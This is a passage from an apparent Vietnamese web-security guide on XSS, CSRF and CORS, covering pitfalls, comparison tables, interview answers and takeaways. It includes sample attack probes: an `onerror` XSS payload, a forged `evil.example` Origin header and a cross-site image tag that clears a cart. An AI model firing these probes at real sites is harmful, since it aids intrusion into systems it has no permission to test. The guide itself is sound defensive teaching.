3. **Cookie phiên `SameSite=Lax`** không được gửi trong iframe trên trang khác site, nên widget tự nhiên chạy như người dùng chưa đăng nhập; đây là hành vi mong muốn, không phải lỗi cần sửa bằng `SameSite=None`.

Kiểm chứng: `curl -sI https://app.shopnow.vn/checkout | grep -i -E 'x-frame-options|frame-ancestors'` phải thấy `DENY` hoặc `frame-ancestors 'none'`; đường dẫn `/widget/` phải chỉ liệt kê đúng các origin đối tác. Thử nhúng trang thanh toán vào một trang HTML cục bộ, trình duyệt phải từ chối hiển thị và báo lỗi trong console.

## 5. Bẫy thường gặp và sự cố

### 5.1 Hiển thị HTML không qua làm sạch

- **Triệu chứng:** script lạ chạy khi xem nội dung do người dùng nhập.
- **Nguyên nhân:** `th:utext`, `dangerouslySetInnerHTML`, `innerHTML` với dữ liệu người dùng.
- **Cách phát hiện:** tìm các API này trong code; thử payload `<img src=x onerror=alert(1)>` ở mọi trường văn bản.
- **Cách sửa:** escape mặc định, làm sạch bằng danh sách cho phép ở chỗ thật sự cần HTML, CSP.

### 5.2 Tắt CSRF khi xác thực bằng cookie

- **Triệu chứng:** form ở trang khác thay đổi được dữ liệu của người dùng đang đăng nhập.
- **Cách sửa:** bật CSRF cho mọi chuỗi filter dùng cookie; chỉ tắt cho chuỗi xác thực bằng bearer token.

### 5.3 CORS phản chiếu Origin kèm credentials

- **Triệu chứng:** trang bất kỳ đọc được dữ liệu của người dùng đã đăng nhập.
- **Cách phát hiện:** gửi request với `Origin: https://evil.example`, xem response có trả lại đúng origin đó và `Allow-Credentials: true` không.
- **Cách sửa:** danh sách origin chính xác; không bật credentials khi không cần.

### 5.4 Thao tác thay đổi dữ liệu bằng GET

- **Triệu chứng:** một thẻ `<img src="https://app.shopnow.vn/cart/clear">` trên trang khác xoá giỏ hàng.
- **Cách sửa:** `GET` không bao giờ có tác dụng phụ; thao tác thay đổi dùng method khác và đi qua kiểm tra CSRF.

:::pitfall CORS không chống CSRF
CORS chỉ quyết định trang khác có **đọc** được response hay không. Form `POST` từ trang khác vẫn được trình duyệt gửi tới server, kèm cookie (nếu `SameSite` cho phép), dù CORS cấu hình chặt đến đâu. Chống CSRF bằng token, `SameSite` và kiểm tra `Origin`, không bằng CORS.
:::

## 6. Trade-off, so sánh và khi nào không dùng

| | XSS | CSRF | CORS |
|---|---|---|---|
| Bản chất | Code kẻ tấn công chạy trong origin của bạn | Trang khác gửi request mang cookie của nạn nhân | Cơ chế cho phép origin khác đọc response |
| Điều kiện | Dữ liệu không đáng tin được hiển thị như code | Xác thực tự gửi (cookie) + request đoán được | Trình duyệt, khác origin |
| Phòng thủ chính | Mã hoá đầu ra, làm sạch HTML, CSP | CSRF token, `SameSite`, kiểm tra `Origin` | Danh sách origin chính xác, không credentials nếu không cần |
| Bearer token trong header | Vẫn bị (token trong JS bị đọc) | Không bị | Cần CORS nếu khác origin |

| Phòng thủ CSRF | Ưu | Nhược |
|---|---|---|
| Token đồng bộ | Mạnh, không phụ thuộc trình duyệt | Phải đưa token vào mọi form và request |
| `SameSite=Lax` | Tự động, không sửa code | Không chặn tên miền con cùng site, `GET` có tác dụng phụ |
| Kiểm tra `Origin` | Đơn giản | Một số request không có `Origin` (trình duyệt cũ, điều hướng) |

## 7. Góc phỏng vấn

:::interview "CSRF, XSS và CORS khác nhau thế nào? Phòng chống từng loại ra sao?"
Cả ba xoay quanh same-origin policy (trang khác origin không được đọc dữ liệu của nhau, nhưng vẫn gửi được request). XSS: kẻ tấn công chạy script trong origin của bạn (stored, reflected, DOM), có toàn quyền như trang; chống bằng mã hoá đầu ra theo ngữ cảnh, làm sạch HTML bằng danh sách cho phép, CSP không `unsafe-inline`, `nosniff`, cookie `HttpOnly`. CSRF: trang khác khiến trình duyệt gửi request kèm cookie của nạn nhân; chống bằng CSRF token (Spring Security bật mặc định), `SameSite=Lax/Strict`, kiểm tra `Origin`, không có tác dụng phụ trên `GET`; không áp dụng khi xác thực bằng bearer token trong header. CORS không phải lỗ hổng mà là cơ chế nới SOP; sai cấu hình (phản chiếu Origin kèm credentials) mới nguy hiểm; CORS không bảo vệ server và không chống CSRF.
:::

:::interview "CORS hoạt động thế nào? Preflight là gì, cấu hình sai nào nguy hiểm?"
Trình duyệt gửi `Origin`; server trả `Access-Control-Allow-Origin` để cho phép JavaScript của origin đó đọc response. Request không đơn giản (JSON, `PUT`, `DELETE`, header `Authorization`) kéo theo preflight `OPTIONS` với `Access-Control-Request-Method` và `-Headers`; server trả method, header được phép và `Max-Age`; chỉ khi preflight thành công request thật mới được gửi. Trong Spring Security, `cors()` đặt `CorsFilter` trước xác thực để preflight không bị 401. Nguy hiểm: phản chiếu mọi Origin kèm `Allow-Credentials: true`, cho phép `null`, so khớp hậu tố lỏng, thiếu `Vary: Origin` khi có cache; `*` không đi được với credentials.
:::

## Key takeaways

- Same-origin policy chặn đọc, không chặn gửi; XSS vượt qua nó từ bên trong, CSRF lợi dụng việc gửi, CORS nới lỏng việc đọc.
- Chống XSS bằng mã hoá đầu ra theo ngữ cảnh, làm sạch HTML bằng danh sách cho phép, và CSP không `unsafe-inline`.
- Xác thực bằng cookie thì bật CSRF: token, `SameSite`, kiểm tra `Origin`; `GET` không có tác dụng phụ.
- CORS dùng danh sách origin chính xác, chỉ bật credentials khi cần; CORS không bảo vệ server và không chống CSRF.
- Giữ các header bảo mật mặc định của Spring Security, thêm CSP, `Referrer-Policy`, `frame-ancestors`.
